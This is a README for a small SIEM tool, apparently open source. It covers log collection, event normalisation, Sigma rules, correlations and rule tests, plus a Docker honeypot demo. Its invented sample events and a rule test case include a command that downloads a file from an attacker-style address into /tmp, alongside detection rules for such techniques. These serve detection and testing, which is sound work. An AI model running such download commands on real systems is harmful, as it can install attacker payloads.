# minisiem

A small SIEM (*security information and event management*): one place for the events of many programs. An attack is
often in more than one log. Somebody tries passwords on one server, logs in, downloads a program, and this program asks
for a strange name in the DNS. In four logs with four formats, nobody sees that this is one story.

minisiem collects events from log files, syslog and HTTP, brings them into one form, and stores them. [Rules](#rules) find attacks in them,
many events become one [alert](#alerts), and people work with the alerts in a [dashboard](#dashboard). Three other projects of this repository are its
[eyes](#the-other-projects): loghunter, netsentry and honeytrap.

## The demo

This needs Docker, and nothing else. The first time, it takes some minutes:

```console
$ cd projects/09-minisiem/demo
$ docker compose up --build --detach
$ docker compose ps --all --format 'table {{.Service}}\t{{.Status}}\t{{.Ports}}'
SERVICE     STATUS                      PORTS
alerts      Up 25 seconds
attacker    Exited (0) 24 seconds ago
collect     Up 26 seconds (healthy)
dashboard   Up 25 seconds               127.0.0.1:8515->8515/tcp
firewall    Up 28 seconds (healthy)     127.0.0.1:2222->2222/tcp, 127.0.0.1:8080->8080/tcp
honeytrap   Up 26 seconds
office      Exited (0) 24 seconds ago
$ docker compose exec dashboard python -m minisiem user add ijlal --role analyst --db /siem/siem.sqlite3
kfOyyei4qTTasFnE9erImIiX
minisiem: this is the password of 'ijlal'. Nobody can see it a second time
minisiem: 'ijlal' should change it after the first login, so that only he knows it
```

Open `https://127.0.0.1:8515/` and log in. The browser warns you, because nobody has signed the certificate. This is right here.

![The dashboard with eight alerts. Seven of them are about the address 203.0.113.50, and one about 192.0.2.10](docs/demo.png)

One person, 203.0.113.50, did all of this, and each program has seen only a part of it. (The numbers are from the picture. Yours can be different.)

| When | What he did | Who saw it | Alert |
|---|---|---|---|
| 25 minutes ago | He looked for open ports of the server web01 | netsentry, in a capture of the network | 1 |
| 18 minutes ago | He tried 35 passwords there, and one more was right | loghunter, in the log of web01 | 6, 7, 8 |
| 15 minutes ago | A program on web01 (192.0.2.10) calls its master every 20 seconds | netsentry | 2 |
| now | He found the honeypot, guessed a password, and wanted to download something | honeytrap | 3, 4 |
| | **The same address is in all three logs** | **only minisiem** | **5** |

The first three are invented ([`make_data.py`](demo/make_data.py)), and netsentry and loghunter really read them. The last one is real traffic: a small program
([`attacker.py`](demo/attacker.py)) visits the real honeypot. This stays inside of your computer.

There is also a trick in the log of web01. His user name was `root from 192.0.2.20 port 22 ssh2`, so this line has two addresses. 192.0.2.20 belongs to a colleague. minisiem did not
believe it, and the colleague is in no alert.

Now be a visitor too. After about ten seconds, there is a new alert about 203.0.113.1. This is you, because this is the address that Docker gives to your computer:

```console
$ curl -s http://127.0.0.1:8080/.env | head -1
APP_ENV=production
$ docker compose logs --no-log-prefix alerts | grep '^{' | tail -1 | jq -c '[.level, .title, .subject]'
["low","Somebody visits the honeypot",{"source.ip":"203.0.113.1"}]
$ docker compose down --volumes        # stop it, and delete everything
```

### The containers

| Container | Does | Network | Can write to |
|---|---|---|---|
| `collect` | `collect` | none | the database |
| `alerts` | `alert update`, every 10 seconds | none | the database |
| `dashboard` | `dashboard` | its own. The attacker is not in it | the database, `/tmp` |
| `office` | makes the invented data, and gives it to netsentry. Then it ends | none | the database, its data |
| `honeytrap`, `firewall` | [project 07](../07-honeytrap#in-a-container), with all of its walls | the "internet" of the demo | the log of the honeypot |
| `attacker` | visits the honeypot, and ends | the "internet" of the demo | nothing |

- **`collect` and `alerts` have no network.** They take apart what attackers write. If somebody finds a bug there, he cannot send anything out. The dashboard shows these texts too, but your
  browser must reach it, so it has a network, and with it a way out.
- **The honeypot cannot reach minisiem.** They only share its log, and `collect` can only read it. So nobody can change the evidence through minisiem.
- All of them run without root, without special rights, and with a filesystem that is read-only.
- **An intruder in the honeypot can write into its log.** I tried it: lines that are not as expected are refused, and `health` shows it. In my first version, the dashboard waited until
  `collect` was *healthy*. So one false line would have kept the dashboard away for an hour, after each start. Now nobody waits for this.
- If you have a real honeypot in `projects/07-honeytrap`, its file `.env` opens the ports to the internet. The demo ignores this file, and always listens on 127.0.0.1.

## The first steps

Without Docker, and with only a few events:

```console
$ python tests/samples.py events.jsonl
$ minisiem add events.jsonl --db siem.sqlite3
minisiem: 'events.jsonl': 8 events stored
minisiem: 'events.jsonl': line 9: unknown field 'source.adress'
minisiem: 'events.jsonl': lines that are NOT stored: 1
$ minisiem search failed --where source.ip=198.51.100.7 --db siem.sqlite3 | jq -c '[."@timestamp"[11:19], ."user.name"]'
["08:14:07","deploy"]
["08:14:05","deploy"]
["08:14:03","root"]
["08:14:01","admin"]
```

All events here are invented. What happened on this server after the last attempt?

```console
$ minisiem search --where host.name=web01.example.com --since 2026-12-30T08:14:09Z --db siem.sqlite3 | jq -c .
{"@timestamp":"2026-12-30T08:15:02.500000Z","event.module":"auditd","event.category":["process"],"event.type":["start"],"host.name":"web01.example.com","user.name":"deploy","process.command_line":"curl -o /tmp/x http://203.0.113.9/x","process.pid":5120,"event.ingested":"2026-12-30T14:03:48.143732Z"}
{"@timestamp":"2026-12-30T08:14:09.000000Z","event.module":"sshd","event.category":["authentication"],"event.outcome":"success","host.name":"web01.example.com","source.ip":"198.51.100.7","source.port":40109,"user.name":"deploy","message":"Accepted password for deploy from 198.51.100.7 port 40109 ssh2","event.ingested":"2026-12-30T14:03:48.143611Z"}
```

He guessed the password of `deploy`, and less than a minute later, `deploy` downloaded a program. Nobody can look for this by hand
every day, so there are [rules](#rules) and [alerts](#alerts).

## Install

```bash
cd projects/09-minisiem
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"
```

Python 3.11 or newer. SQLite comes with Python. To collect UDP, it needs Linux. It needs six other packages, four of them for parts that I
should not write myself: FastAPI and uvicorn for `serve` and `dashboard`, because small mistakes in a parser for HTTP are real attacks, PyYAML to
read the rules, RE2 (`google-re2`) for regular expressions, and `argon2-cffi` for passwords. The other two are projects of this repository.
[passaudit](../01-passaudit) says if a new password is easy to guess, and [loghunter](../03-loghunter) understands the messages of SSH.

## Commands

| Command | What it does |
|---|---|
| `add FILE... --db DB` | Stores the events of a file, one JSON object in each line. Of each file, either all good lines are stored, or none |
| `add FILE... --format honeytrap`, `--format netsentry` | The same for the log of the honeypot, and for a report of netsentry |
| `collect --config FILE --db DB` | Reads log files and the network all the time, until Ctrl+C |
| `serve --db DB` | Takes events over HTTP from programs that have a key, until Ctrl+C |
| `key add NAME --db DB`, `key list`, `key revoke NAME` | Says who may use `serve` |
| `health --db DB` | Shows if every source of `collect` works |
| `search [WORD]... --db DB` | Prints the events that fit **all** conditions, the newest first |
| `check-rules RULE...` | Says which Sigma rules can be used, and what is wrong with the others. A `RULE` is a file or a folder |
| `test-rules RULE...` | Compares each rule with its own test events. A rule without test events does not pass |
| `detect RULE... --db DB` | Prints the events that the rules find, in the order in which they arrived. This is to try rules |
| `alert update RULE... --db DB` | Checks the events that are new since the last time, and makes alerts. Prints the ones that are new or open again |
| `alert list [--all] --db DB` | Shows the alerts that are not closed, the most important one first |
| `alert show ALERT --db DB` | Prints the events of an alert, and what happened to it |
| `alert set ALERT STATE [--why TEXT] --db DB` | Changes the state: `open`, `acknowledged` or `closed` |
| `dashboard --db DB` | Shows alerts and events in a browser, to people who have a login, until Ctrl+C |
| `user add NAME --role ROLE --db DB`, `user role NAME ROLE`, `user reset NAME`, `user remove NAME`, `user list` | Says who may use `dashboard` |
| `audit --db DB` | Prints who did what, the newest entry first |
| `prune --days N --db DB` | Deletes what arrived more than N days ago, alerts that were closed before this, and the audit log from before this |

| Condition for `search` | Finds |
|---|---|
| `failed` | this word, anywhere in the event. `Failed` is the same |
| `'failed password'` | these words in this order |
| `'fail*'` | all words that begin like this |
| `--where source.ip=192.0.2.1` | events where this field has exactly this value |
| `--since 2026-12-30T08:00:00Z`, `--until ...` | a part of the time. A time always needs a zone (`Z` or `+05:00`) |

Exit codes: 0 everything is fine, 1 some lines are no events, some rules cannot be used or fail their tests, a source is not healthy,
or an alert is open, 2 usage error, 3 it did not work.

A question with a mistake is an error, and not "no such event". That would sound as if nothing had happened:

```console
$ minisiem search --where source.adress=203.0.113.9 --db siem.sqlite3
minisiem: unknown field 'source.adress'
```

## Collecting logs

A [settings file](examples/sources.toml) says what to read. Each source has a name, one of `file`, `udp` or `tcp`, and a
format: `syslog` for normal log lines, `json` for events with the names below, or `honeytrap` for [the log of the honeypot](#the-other-projects).

```toml
[server-log]
file = "server.log"
format = "syslog"
zone = "Asia/Karachi"    # for times without a zone, such as "Dec 30 13:14:01"

[network]
udp = 5514               # only a number: only programs on this computer can send
format = "syslog"
silent_minutes = 60      # "minisiem health" complains after one hour without an event

[programs]
tcp = 5515
format = "json"
```

Start it in one terminal, and send something from another one (this needs `bash`):

```console
$ touch server.log
$ minisiem collect --config examples/sources.toml --db siem.sqlite3
minisiem: [server-log] reading syslog from 'file server.log'
minisiem: [network] reading syslog from 'udp 127.0.0.1:5514'
minisiem: [programs] reading json from 'tcp 127.0.0.1:5515'
```

```console
$ echo 'Dec 30 13:14:01 web01 sshd[4120]: Failed password for root from 198.51.100.7 port 40101 ssh2' >> server.log
$ echo '<13>1 2026-12-30T08:14:05Z fw1 filter 7 - - blocked 198.51.100.7' > /dev/udp/127.0.0.1/5514
$ echo '{"@timestamp": "2026-12-30T08:14:09Z", "user.name": "root", "source.ip": "198.51.100.7"}' > /dev/tcp/127.0.0.1/5515
$ echo '{"@timestamp": "2026-12-30T08:14:09Z", "user": "root"}' > /dev/tcp/127.0.0.1/5515
$ minisiem search --db siem.sqlite3 | jq -c 'del(."event.ingested")'
{"@timestamp":"2026-12-30T08:14:09.000000Z","user.name":"root","source.ip":"198.51.100.7","minisiem.source":"programs","minisiem.sender":"127.0.0.1"}
{"@timestamp":"2026-12-30T08:14:05.000000Z","log.syslog.priority":13,"log.level":"notice","host.name":"fw1","process.name":"filter","process.pid":7,"message":"blocked 198.51.100.7","minisiem.source":"network","minisiem.sender":"127.0.0.1"}
{"@timestamp":"2026-12-30T08:14:01.000000Z","host.name":"web01","process.name":"sshd","process.pid":4120,"message":"Failed password for root from 198.51.100.7 port 40101 ssh2","event.module":"sshd","event.category":["authentication"],"event.action":"ssh-failed","event.outcome":"failure","user.name":"root","source.ip":"198.51.100.7","source.port":40101,"labels.method":"password","minisiem.source":"server-log"}
$ minisiem health --db siem.sqlite3
SOURCE               STATE          STORED   REFUSED      LOST  LAST EVENT (UTC)      WHY
network              ok                  1         0         0  2026-12-31 18:13:49
programs             trouble             1         1         -  2026-12-31 18:13:49   unknown field 'user'
server-log           ok                  1         0         -  2026-12-31 18:13:49
```

The three times had three forms, and now they are the same. The line of `sshd` was only a text, and now it has fields such as `source.ip`. The fourth line had a wrong
name, so its sender must be repaired. `health` shows this, and ends with the exit code 1.

`host.name` is only what the sender says about itself. `minisiem.sender` is the address where it really came from (with UDP,
even this can be false).

### When the sources are faster than the database

All sources go through one buffer into the database. It has a limit of 32 MB. Without a limit, a flood would fill the memory,
and Linux would end the program. When the buffer is full, minisiem stops reading. This is called *back-pressure*:

| Source | What happens then | Lost? |
|---|---|---|
| `file` | It is read later | no |
| `tcp` | The buffer of Linux gets full too, and TCP tells the sender to wait | no |
| `udp` | UDP cannot say "wait", so Linux throws datagrams away | yes, and Linux counts them. `health` shows the number |

One loud source cannot cover the others: after each line, the next source has its turn. If the database is full or somebody
else is writing, everything waits, and goes on later.

### Files

minisiem reads a file like `tail -F`, but it remembers its place. The place is stored together with the events, in one
transaction. So even after `kill -9`, no line is missing, and no line is there twice.

`logrotate` gives the file a new name and begins a new one, sometimes more than once while minisiem waits. A place is not only
a position. It also has a hash of the 256 bytes in front of it. With this, minisiem finds the old file under its new name
(`auth.log.1`), reads its end, and then all newer files, one after the other.

If the file was emptied and there is no copy, this is `trouble` in `health`. An attacker does this to hide what he did. He
can empty the file on the server, but not what minisiem has already read.

### Syslog

Both formats are read, the old one (`Dec 30 08:14:01 web01 sshd[4120]: ...`) and the new one of RFC 5424. The old one has no year and
no zone. minisiem takes the newest year that is not in the future, and the `zone` in the settings, or the one of this computer.

**A message that fits no format is still an event.** The whole text is then the `message`. The sender could be a strange device, or an
attacker who tries to be invisible.

**A line break is dangerous.** Over TCP, most programs end a message with a line break. If one of them writes a text from an
attacker with a line break in it, he can write the next message as he likes. So there is a second way: the length is in front
(`83 <38>1 2026-...`). minisiem knows both. The first message decides for the whole connection, so nobody can change it later.
In `rsyslog`, it is `TCP_Framing="octet-counted"`, and in `syslog-ng`, it is the driver `syslog()`.

**Syslog has no password.** With only a number for the port, only this computer can send. For other addresses, `allow` is
necessary, or minisiem does not start:

```toml
[office]
tcp = "192.0.2.1:5514"
format = "syslog"
allow = ["192.0.2.10", "192.0.2.64/26"]
```

### Health

An attacker who is in can stop the log. For a normal tool, this looks like a quiet day. So silence has its own state:

| State | Meaning |
|---|---|
| `stopped` | `collect` has given no sign of life for one minute. Maybe it is not running, or cannot write. All other numbers are old |
| `failing` | It cannot be read now, for example because the file is gone |
| `silent` | It works, but there was no event for `silent_minutes` (normally one day) |
| `trouble` | In the last hour, something was refused or lost, or a file was emptied |
| `ok` | None of this |

If more than one is true, you see the first one. `collect` writes these numbers every 10 seconds, and with all events. Use the exit
code to send yourself a message, for example with cron.

I measured it on a small server with two processors:

| | |
|---|---|
| `file` or `tcp`, 100,000 lines | 15 seconds, 61 MB of memory. All are stored |
| `file`, 100,000 lines of `sshd`, which loghunter reads | 21 seconds, 85 MB of memory. All are stored |
| `udp`, 100,000 datagrams, 5,000 each second | all are stored |
| `udp`, 100,000 datagrams at once (0.5 seconds) | 14,179 are stored, and 85,821 are counted as lost |

## Events over HTTP

Syslog has no password, no encryption, and no answer, so a program never knows if its event has arrived. With `serve`, every program
has its own key and gets an answer, and the way from other computers is always encrypted.

```console
$ (umask 077; minisiem key add web01 --db siem.sqlite3 > web01.key)
minisiem: this is the key of 'web01'. Nobody can see it a second time, so store it now
$ minisiem serve --db siem.sqlite3
minisiem: taking events at http://127.0.0.1:8514/v1/events
```

Then send the events from another terminal, one JSON object in each line. With `-H @<(...)`, the key is not in the list of
processes, which every user of the computer can read. (This needs `bash`.)

```console
$ send() {
    curl -H @<(echo "Authorization: Bearer $(cat web01.key)") -H 'Content-Type: application/x-ndjson' \
        --data-binary @"$1" http://127.0.0.1:8514/v1/events
}
$ send events.jsonl
{"stored":0,"error":"lines that are no events: 1","lines":[{"line":9,"error":"unknown field 'source.adress'"}]}
$ head -n 8 events.jsonl > events-good.jsonl
$ send events-good.jsonl
{"stored":8}
$ minisiem key list --db siem.sqlite3
KEY                        STORED  LAST EVENT (UTC)      CREATED (UTC)
web01                           8  2026-12-30 21:57:36   2026-12-30 21:57:33
```

**The answer 200 means that every event is on the disk. Every other answer means that nothing of this request is stored.** So
a program always knows what to do:

| Answer | Why | What the program should do |
|---|---|---|
| 200 | Everything is stored | Forget the events |
| 401 | No key, a wrong one, or a revoked one. It is always the same answer | Ask the owner of minisiem |
| 411, 415 | No `Content-Length`, or another type than `application/x-ndjson`, or compressed | It must be repaired |
| 413 | More than 1 MB or 1,000 lines | Send smaller parts |
| 422 | Some lines are no events. The answer has the first ten of them | Repair these lines, and send all again |
| 429 | More than `--per-minute` requests (normally 120) with this key | Wait as long as `Retry-After` says |
| 503 | The database is full, or another program is writing for a long time | Try it again later |

The checks are in the order of their price. Who has no key can only make minisiem calculate one hash and look for it. The limits
come next, and a body that is too large is refused before it is read. Only then, minisiem looks at the events.

### Keys

The database has only the SHA-256 of a key, so nobody can use a stolen database to send events. For a password, SHA-256 is much
too fast: an attacker can try billions of them in a second. But he only finds what people choose. A key has 256 random bits, and nobody
can try so many. A slow hash such as Argon2 would even help the attacker: every wrong key would cost us a lot of time.

`key revoke` works at once, also for a request that is on its way. The key is checked at the beginning, and a second time in
the same transaction that stores the events.

`minisiem.source` is the name of the key, for example `api:web01`. The sender cannot choose it. So if somebody steals this key and
sends false events, you know which ones: `minisiem search --where minisiem.source=api:web01`.

### Other computers

With only a port, only this computer can send. For all others, `serve` wants a certificate, because without encryption,
everybody on the way could read the key. It needs TLS 1.3.

```console
$ minisiem serve --listen 192.0.2.1:8514 --db siem.sqlite3
minisiem: other computers can reach 192.0.2.1, and everybody on the way could read the keys and the events. Use --tls-cert and --tls-key
```

### What uvicorn does not do

I read its code and tried it. Four things were missing or not what I wanted, and all four are in [`server.py`](src/minisiem/server.py):

| uvicorn alone | Now |
|---|---|
| It waits for ever for a client that sends nothing, or one byte in a minute (*Slowloris*) | A request and its answer have 60 seconds together |
| It believes the header `X-Forwarded-For` from this computer, so every program here could choose its own address | It is ignored |
| If a refused client sends more and more, it reads all of it for ever | This also ends after 60 seconds |
| One client can take all places | 100 connections, and not more than 20 from one address |

I measured it on a small server with two processors:

| | |
|---|---|
| 4 programs, 1,000 events in each request | 100,000 events in 10 seconds, 65 MB of memory |
| 4 programs, only one event in each request | 1,200 requests in a second |

In both cases, `--per-minute` was very high. With the normal limit, one key can send 2,000 events in a second.

## The other projects

Each of them sees something that minisiem alone does not see:

| Project | What it gives | How it gets into minisiem |
|---|---|---|
| [loghunter](../03-loghunter) | It understands the messages of `sshd`: who, from where, and did it work? | By itself. minisiem uses it for every syslog line from `sshd`, from files and from the network |
| [honeytrap](../07-honeytrap) | Everything that a client does in the honeypot | `format = "honeytrap"` in the settings of `collect`, or `add --format honeytrap` |
| [netsentry](../06-netsentry) | Port scans, ARP spoofing, DNS tunnels, beacons and passwords without encryption, in a capture | `add --format netsentry`, once for each capture |

```console
$ netsentry detect --format json office.pcapng > report.json
$ minisiem add report.json --format netsentry --db siem.sqlite3
minisiem: 'report.json': 3 events stored
```

They have their own names for everything, and [`sshd.py`](src/minisiem/sshd.py) and [`tools.py`](src/minisiem/tools.py) turn them into ours. After this, all events go through the same check as events from
outside. None of these tools is trusted, because all of them write down what attackers send.

**loghunter is not a second program here.** It could read `auth.log` itself and write its results into another file. But then, somebody would have to remember what is already done, and after a
crash, lines would be missing or be there twice. `collect` has solved this already. So minisiem only asks loghunter what a message means.

| Message of `sshd` | What the event says |
|---|---|
| A login, or an attempt | `event.outcome` is `success` or `failure`, with `user.name` and `source.ip` |
| `message repeated 4 times: [ Failed password ... ]` | Four events. Normally, rsyslog on Ubuntu writes this. If it were one, five attempts would be two events, and the rule that waits for five would be silent |
| `Invalid user`, `Partial`, `Failed none` | No `event.outcome`, because these are no attempts. If they were a `failure`, one attempt would count twice |
| Two addresses, and nobody knows which one is false | `labels.not_understood` says why, and there is a rule for it. The text stays |

**The passwords stay in the honeypot.** Its log has real ones, from people who tried the wrong server. A SIEM is read by many people and kept for a long time, so `password` and `bait` are not copied. If the
password was in the address (`/login?password=...`), everything after the `?` is left out. The line `data` has everything that a client sent, so it is not copied at all. For all of this, look into the original log.

**A quiet honeypot and a dead one look the same.** But honeytrap writes every minute that it is alive. With `silent_minutes = 5`, `health` shows after five minutes that it has stopped.

**netsentry must give the whole report.** Its normal output has one line for each alert, and `add` refuses it: these lines do not say if the whole capture was read. A report does, so there is always one event about
the capture, and a rule for the case that a part of it is missing. Of a report with a mistake, nothing is stored.

**An attacker must not choose if his event is stored.** I looked for values that he can choose and minisiem would refuse, and found one with the real honeypot: in SSH, "please connect me to port 4,294,967,295" is
possible. This is no port, so the event would have been refused, and with it his attempt. Now it is stored, and the number is in `labels.port`.

## How an event looks

One program writes `rhost`, another one `src_ip`, and the third one `client`. A rule would have to know all of them. So
every event gets the same names, and they are not mine: they are a part of the
[Elastic Common Schema](https://www.elastic.co/docs/reference/ecs) 9.5, which many tools know. `{"source": {"ip": "192.0.2.1"}}` and
`{"source.ip": "192.0.2.1"}` are the same. Only `@timestamp` is necessary.

| Fields | What they can have |
|---|---|
| `@timestamp` | when it happened. Always stored in UTC |
| `event.kind`, `event.category`\*, `event.type`\*, `event.outcome` | only the words that ECS allows, such as `authentication` or `failure` |
| `host.os.type` | `linux`, `macos`, `windows`, `unix`, `android` or `ios` |
| `source.ip`, `destination.ip`, `host.ip`\* | an IP address |
| `source.port`, `destination.port`, `process.pid`, `event.severity`, `http.response.status_code` | a whole number |
| `source.mac`, `destination.mac` | a MAC address, stored as `00-00-5E-00-53-AF` |
| `host.name`, `observer.name`, `source.domain`, `destination.domain`, `dns.question.name`, `url.domain` | a name, stored in small letters and without the last dot |
| `file.hash.sha256` | a SHA-256 hash |
| `message`, `tags`\*, `event.action`, `event.code`, `event.original`, `event.module`, `event.dataset`, `log.level`, `log.file.path`, `ecs.version` | text |
| `user.name`, `user.domain`, `user.target.name`, `network.transport`, `network.protocol` | text |
| `process.name`, `process.executable`, `process.command_line`, `process.parent.name`, `process.parent.executable`, `process.parent.command_line` | text |
| `file.name`, `file.path`, `registry.path`, `dns.question.type`, `http.request.method`, `url.original`, `url.path`, `user_agent.original` | text |
| `rule.id`, `rule.name`, `threat.tactic.name`\*, `threat.technique.id`\*, `threat.technique.name`\* | text |
| `labels.` and a name of your own | text. For everything that has no other field |
| `log.syslog.priority`, `log.syslog.procid`, `log.syslog.msgid` | a number from 0 to 191, and two texts |
| `event.ingested`, `minisiem.claimed_time`, `minisiem.cut`\*, `minisiem.source`, `minisiem.sender` | only minisiem writes these |

\* a list. One value without a list is fine too.

**The same thing always has the same form.** A server with IPv6 writes `::ffff:198.51.100.7` for the client `198.51.100.7`. If
both were stored as they are, one attacker would have two names, and a rule would count only a part of his attempts. In
the example above, the line of 08:14:07 had the long form.

**A wrong name or type is an error, a strange text never is.** Names and types come from the program that sends the
event. If they are wrong, somebody must repair this program. But a user name comes from the attacker. If a text
could be a reason to refuse an event, he would choose a text that makes his own event disappear. So:

| In a text | What minisiem does |
|---|---|
| a zero byte, half of a surrogate pair, wrong UTF-8 | stores `U+FFFD` in this place |
| more than 32,768 characters | cuts it, and writes the name of the field into `minisiem.cut` |
| terminal codes, quotation marks, SQL | keeps it. The output is JSON in ASCII, so nothing can reach the terminal |

**Two values for one field are an error.** Of `{"user.name": "root", "user.name": "bob"}`, Python takes the last value, and
other programs take the first one. An attacker can use this to show two programs two different users.

## Rules

[Sigma](https://sigmahq.io) is a format for rules that many SIEMs can read. A rule is a small file. It says which events it looks
at, and what they must have. This is a part of [`rules/ssh_failed_login.yml`](rules/ssh_failed_login.yml):

```yaml
logsource:
  product: linux
  service: sshd
detection:
  understood:                       # from a program that has already understood the message
    event.outcome: failure
  text:                             # a normal line from syslog
    message|startswith:
      - 'Failed password for '
      - 'Failed publickey for '
  condition: understood or text
```

`understood` and `text` are *searches*. In a search, all fields must fit. If a field has a list of values, one of them is enough.
The `condition` puts the searches together. With the events from the beginning:

```console
$ minisiem check-rules rules
LEVEL          ATT&CK               ALERT  RULE
high           T1557.002            no     ARP spoofing
medium         T1071                yes    Program that calls home regularly
medium                              yes    A capture could not be read completely
medium         T1040                yes    Password without encryption
medium         T1027                yes    Command line that is too long for minisiem
high           T1071.004            yes    Data in DNS questions
medium         T1105                yes    Download to a folder for temporary files
medium         T1059                yes    Commands in the honeypot
low            T1595                no     Contact with the honeypot
medium                              yes    The honeypot does not work
low            T1046                yes    Port scan
low            T1110                no     Failed SSH login
informational  T1078                no     SSH login
medium                              yes    SSH message that nobody understands
high           T1557.002            yes    A computer says that it is another one
low            T1595                yes    Somebody visits the honeypot
high           T1595                yes    The same address in two different logs
medium         T1110.001            yes    Many failed SSH logins from one address
medium         T1110.003            yes    Failed SSH logins of many users from one address
high           T1110.001 T1078      yes    SSH login after many failed ones
minisiem: rules that can be used: 20
$ minisiem detect rules --db siem.sqlite3 | jq -c '[.event_id, .rule.level, .rule.title, .event."user.name"]'
minisiem: rules that can be used: 20
minisiem: correlations that are not used here, but only in 'alert update': 6
minisiem: events checked: 8, matches: 6
[1,"low","Failed SSH login","admin"]
[2,"low","Failed SSH login","root"]
[3,"low","Failed SSH login","deploy"]
[4,"low","Failed SSH login","deploy"]
[5,"informational","SSH login","deploy"]
[6,"medium","Download to a folder for temporary files","deploy"]
```

**A rule works completely, or there is an error.** minisiem knows only a part of Sigma. If it skipped what it does not know, the rule
would still be in the list, and everybody would believe that it works. Only an attacker would notice that it does not. So these are
all errors: an unknown field or modifier, a word that no event can have, and a search that the condition does not use. Here,
somebody wrote `failed` for `failure`, and somebody else forgot one of his searches in the condition:

```console
$ minisiem check-rules rules/new.yml
LEVEL          ATT&CK               ALERT  RULE
minisiem: 'rules/new.yml': detection: understood: 'event.outcome': not one of: failure, success, unknown
minisiem: rules that are NOT used: 1
minisiem: rules that can be used: 0
$ minisiem check-rules rules/new.yml
LEVEL          ATT&CK               ALERT  RULE
minisiem: 'rules/new.yml': detection: condition: the search 'folder' is never used
minisiem: rules that are NOT used: 1
minisiem: rules that can be used: 0
```

One bad rule does not switch off the others. `detect` and `alert update` work with the good ones, but the exit code is 1.

### Correlations: rules that count

One failed login is normal. Five from the same address in ten minutes are not. No single event shows this, so there is a second kind of rule.
It looks at what other rules have found. This is a part of [`rules/ssh_many_failed_logins.yml`](rules/ssh_many_failed_logins.yml):

```yaml
correlation:
  type: event_count
  rules: ssh_failed_login     # the name of another rule
  group-by: source.ip         # count for each address
  timespan: 10m
  condition:
    gte: 5                    # five or more
```

| `type` | The correlation is complete if, in one window, there are |
|---|---|
| `event_count` | enough events |
| `value_count` | enough different values of a field. `condition` also needs this `field`, such as `user.name` |
| `temporal` | events of all rules in the list |
| `temporal_ordered` | events of all rules in the list, in this order |

The window slides: for each event, minisiem looks at the ten minutes before it. With fixed windows (8:00 to 8:10, 8:10 to 8:20), an attacker could
make four attempts at 8:09 and four at 8:11, and nobody would see eight.

**A correlation can use another one.** [`rules/ssh_login_after_many_failed.yml`](rules/ssh_login_after_many_failed.yml) looks for "many failed logins"
first, and then for a login that works, from the same address. This is the alert that somebody should read first.

**A correlation can look at more than one kind of log.** [`rules/one_address_in_two_logs.yml`](rules/one_address_in_two_logs.yml) counts how many different logs have the same address in one day: failed logins, the honeypot,
and port scans. Two are enough. Each of these alone happens all day on the internet, so their level is `low`. Together, they are `high`.

**Events do not always arrive in the right order.** A computer was offline, and sends its log an hour later. So the window goes by the time in the
event. A late event can also complete a window that ends after it.

**Which rules give alerts?** This is as in Sigma. A rule that is only a part of a correlation gives no alert of its own, or each mistyped password would be one.
With `generate: true` in the correlation, its rules give alerts too. The level `informational` never gives one: a login that works is
normal, but the correlation needs it. `check-rules` shows the answer for each rule in the column `ALERT`.

An event without the field in `group-by` is not ignored. All of these events are one group, `{"source.ip": null}`. This can give a false
alarm. But if they were ignored, nobody would notice that a program forgets the address.

### Rules as code

`check-rules` finds a rule that cannot work. But a rule can be correct Sigma and still look for the wrong thing. If somebody writes `Faild
password`, the rule is silent for ever, and silence looks like a quiet day. So a rule is tested like a program. Next to
`rules/ssh_failed_login.yml`, there is `rules/ssh_failed_login.tests.jsonl`. Each line is an event, and says if the rule must find it, and why:

```json
{"match": true, "why": "a line from syslog", "event": {"@timestamp": "2026-12-30T08:14:01Z", "host.name": "web01", "process.name": "sshd", "message": "Failed password for root from 198.51.100.7 port 40101 ssh2"}}
{"match": false, "why": "the attacker chose the user name 'Failed password for root'", "event": {"@timestamp": "2026-12-30T08:14:01Z", "host.name": "web01", "process.name": "sshd", "message": "Invalid user Failed password for root from 198.51.100.7 port 40104"}}
```

```console
$ minisiem test-rules rules | tail -4
minisiem: rules that can be used: 20
minisiem: rules that pass their tests: 20
ok           3         4  The same address in two different logs
ok           2         3  Many failed SSH logins from one address
ok           1         3  Failed SSH logins of many users from one address
ok           2         4  SSH login after many failed ones
```

Now somebody writes `contains` for `startswith` in this rule. `check-rules` is content, because it is still a correct rule. `test-rules` is not:

```console
$ minisiem test-rules rules/ssh_failed_login.yml
RESULT   MATCH  NO MATCH  RULE
FAILED       4         5  Failed SSH login
minisiem: rules that can be used: 1
minisiem: 'rules/ssh_failed_login.tests.jsonl': line 7: the rule finds this: "the attacker chose the user name 'Failed password for root'"
minisiem: rules that do NOT pass their tests: 1
minisiem: rules that pass their tests: 0
```

**A test must be able to fail.** Two events are quickly written, and prove nothing if they are the wrong ones. So all of these are also problems:

| Problem | Why |
|---|---|
| No event that the rule must find, or none that it must not find | With only the first kind, a rule that finds everything would pass |
| The rule does not even look at the events that it must not find, because of its `logsource` | It would not find them with any search, so they prove nothing |
| One of the searches never fits, or always fits | In `understood or text`, one event for `understood` is enough for a match. Nobody would notice a mistake in `text` |
| Test events without a rule | Maybe somebody deleted the rule, and nobody noticed |
| An event that `add` would refuse | A test with an event that cannot exist proves nothing. Both use the same code |

**A correlation is tested with a list of events.** Its test cases have `events` and not `event`. They go into an empty database, and then the same code
runs as for `alert update`. And here, `test-rules` can do more. It makes small mistakes in the correlation: one more or one less, half of the timespan or twice as much,
no `group-by`, no order. If all cases still pass, they are too weak. So the cases must be close to the limit: five events in exactly ten
minutes, and five with the last one a second too late. In this run, somebody had changed 5 to 6:

```console
$ minisiem test-rules rules 2>&1 | grep many_failed_logins
minisiem: 'rules/ssh_many_failed_logins.tests.jsonl': line 1: the rule does not find this: 'five in exactly ten minutes'
minisiem: 'rules/ssh_many_failed_logins.tests.jsonl': line 2: the rule does not find this: 'they do not arrive in the right order'
minisiem: 'rules/ssh_many_failed_logins.tests.jsonl': nobody would notice this mistake: 5 and not 6
```

**CI is the gate.** One of the normal tests runs `test-rules` on the folder `rules`. So `check.sh` and CI are red if a rule is there without its
events, or if somebody changes a rule so that it does not find an old attack any more. A new rule needs two files, and no change in the code.

A good source for test events are real ones. `minisiem search` prints them, and this makes a test case of them:

```console
$ minisiem search curl --db siem.sqlite3 | jq -c '{match: true, why: "from the demo", event: del(."event.ingested")}'
{"match":true,"why":"from the demo","event":{"@timestamp":"2026-12-30T08:15:02.500000Z","event.module":"auditd","event.category":["process"],"event.type":["start"],"host.name":"web01.example.com","user.name":"deploy","process.command_line":"curl -o /tmp/x http://203.0.113.9/x","process.pid":5120}}
```

